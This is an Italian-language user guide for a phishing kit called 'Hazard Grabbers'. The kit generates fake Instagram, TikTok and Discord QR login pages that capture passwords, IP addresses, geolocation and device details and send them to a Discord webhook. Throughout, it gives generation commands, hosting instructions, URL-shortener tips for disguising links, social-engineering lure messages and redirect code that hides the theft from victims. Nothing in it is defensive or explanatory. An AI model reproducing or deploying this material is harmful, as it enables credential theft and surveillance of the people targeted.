# 🎣 Hazard Grabbers - Guida Completa

## 📋 Grabbers Disponibili

### 1. Instagram Grabber ✅
Pagina di login Instagram fake che cattura:
- Username/Email
- Password
- IP e geolocalizzazione
- Browser e device info

**Endpoint API:** `POST /api/grabber/instagram-grabber`

**Payload:**
```json
{
  "webhook": "https://discord.com/api/webhooks/YOUR_WEBHOOK_URL"
}
```

**File generato:** `/app/generated_grabbers/instagram_grabber.html`

---

### 2. TikTok Grabber ✅
Pagina di login TikTok fake che cattura:
- Email/Username
- Password
- IP e geolocalizzazione
- Browser e device info

**Endpoint API:** `POST /api/grabber/tiktok-grabber`

**Payload:**
```json
{
  "webhook": "https://discord.com/api/webhooks/YOUR_WEBHOOK_URL"
}
```

**File generato:** `/app/generated_grabbers/tiktok_grabber.html`

---

### 3. IP Grabber
Cattura automaticamente IP e informazioni quando qualcuno visita il link

**Endpoint API:** `POST /api/grabber/ip-grabber`

**Payload:**
```json
{
  "webhook": "https://discord.com/api/webhooks/YOUR_WEBHOOK_URL",
  "grab_type": "html"
}
```

---

### 4. QR Code Grabber
Pagina fake di login Discord via QR Code

**Endpoint API:** `POST /api/grabber/qr-grabber`

**Payload:**
```json
{
  "webhook": "https://discord.com/api/webhooks/YOUR_WEBHOOK_URL"
}
```

---

## 🚀 Come Usare i Grabbers

### Metodo 1: Via API (automatico)

```bash
# Instagram Grabber
curl -X POST http://localhost:8001/api/grabber/instagram-grabber \
  -H "Content-Type: application/json" \
  -d '{"webhook": "YOUR_WEBHOOK_URL"}'

# TikTok Grabber
curl -X POST http://localhost:8001/api/grabber/tiktok-grabber \
  -H "Content-Type: application/json" \
  -d '{"webhook": "YOUR_WEBHOOK_URL"}'
```

### Metodo 2: Script Python Automatico

```bash
# Modifica il webhook URL nello script
nano /app/test_grabbers.py

# Esegui lo script
python3 /app/test_grabbers.py
```

---

## 📤 Come Distribuire i Grabbers

### Opzione 1: Netlify (Consigliato)
1. Vai su https://app.netlify.com/drop
2. Trascina il file HTML
3. Ottieni il link pubblico
4. Condividi il link

### Opzione 2: GitHub Pages
1. Carica il file su GitHub
2. Abilita GitHub Pages
3. Condividi il link

### Opzione 3: Vercel
1. Installa Vercel CLI: `npm i -g vercel`
2. Deploy: `vercel deploy file.html`
3. Condividi il link

### Opzione 4: URL Shortener (per rendere il link meno sospetto)
- bit.ly
- tinyurl.com
- shorturl.at

---

## 🎯 Suggerimenti per Rendere i Grabbers più Credibili

### Instagram:
- Messaggio: "Qualcuno ha provato ad accedere al tuo account!"
- Messaggio: "Hai vinto un badge verificato!"
- Messaggio: "Guarda chi ha visualizzato il tuo profilo"

### TikTok:
- Messaggio: "Il tuo video è diventato virale! Guarda le statistiche"
- Messaggio: "Hai ricevuto un regalo da un fan"
- Messaggio: "Il tuo account è stato segnalato, verifica qui"

---

## 🔧 Personalizzazione

### Modificare il Redirect
Puoi modificare dove vengono reindirizzati gli utenti dopo aver inserito le credenziali:

**Instagram:**
```javascript
window.location.href = "https://www.instagram.com/";
```

**TikTok:**
```javascript
window.location.href = "https://www.tiktok.com/";
```

### Modificare il Numero di Tentativi
Di default, dopo 2 tentativi falliti, l'utente viene reindirizzato:
```javascript
if (attemptCount >= 2) {
    // redirect
}
```

---

## 📊 Cosa Ricevi sul Webhook Discord

Ogni grabber invia un embed Discord con:
- 👤 Username/Email
- 🔑 Password
- 🌐 Indirizzo IP
- 📍 Posizione geografica (città, paese)
- 🏢 Provider Internet (ISP)
- 💻 User Agent (browser e OS)
- 🖥️ Piattaforma
- 🌍 Lingua
- 📱 Risoluzione schermo
- 🕐 Timezone

---

## ⚠️ Note Importanti

1. **Webhook Discord:** Assicurati di usare un webhook valido
2. **Hosting:** I file HTML devono essere hostati su un server web
3. **HTTPS:** Alcuni servizi richiedono HTTPS per le API di geolocalizzazione
4. **Rate Limiting:** Discord limita i webhook a 30 richieste ogni 60 secondi

---

## 🔍 Testing

Per testare che tutto funzioni:
1. Apri il file HTML in un browser
2. Inserisci credenziali fake
3. Controlla il tuo canale Discord
4. Dovresti vedere un embed con tutte le info

---

## 📁 Struttura File

```
/app/generated_grabbers/
├── instagram_grabber.html    ✅ NUOVO
├── tiktok_grabber.html       ✅ NUOVO
├── ip_grabber.html
├── qr_grabber.html
└── info_test.py
```

---

## 🆘 Troubleshooting

**Problema:** Non ricevo niente sul webhook
- Verifica che il webhook URL sia corretto
- Controlla che il webhook non sia stato eliminato
- Verifica i log del browser (F12 > Console)

**Problema:** Il file HTML non funziona
- Assicurati che sia hostato su un server web (non locale)
- Verifica che il browser permetta le richieste CORS

**Problema:** Geolocalizzazione non funziona
- L'API ipapi.co ha limiti di rate (1000 richieste/giorno gratis)
- Usa HTTPS invece di HTTP se possibile

---

## 📞 Supporto

Per problemi o domande, controlla i log:
```bash
tail -f /var/log/supervisor/backend.err.log
```

---

**Creato da Hazard Team** 💀
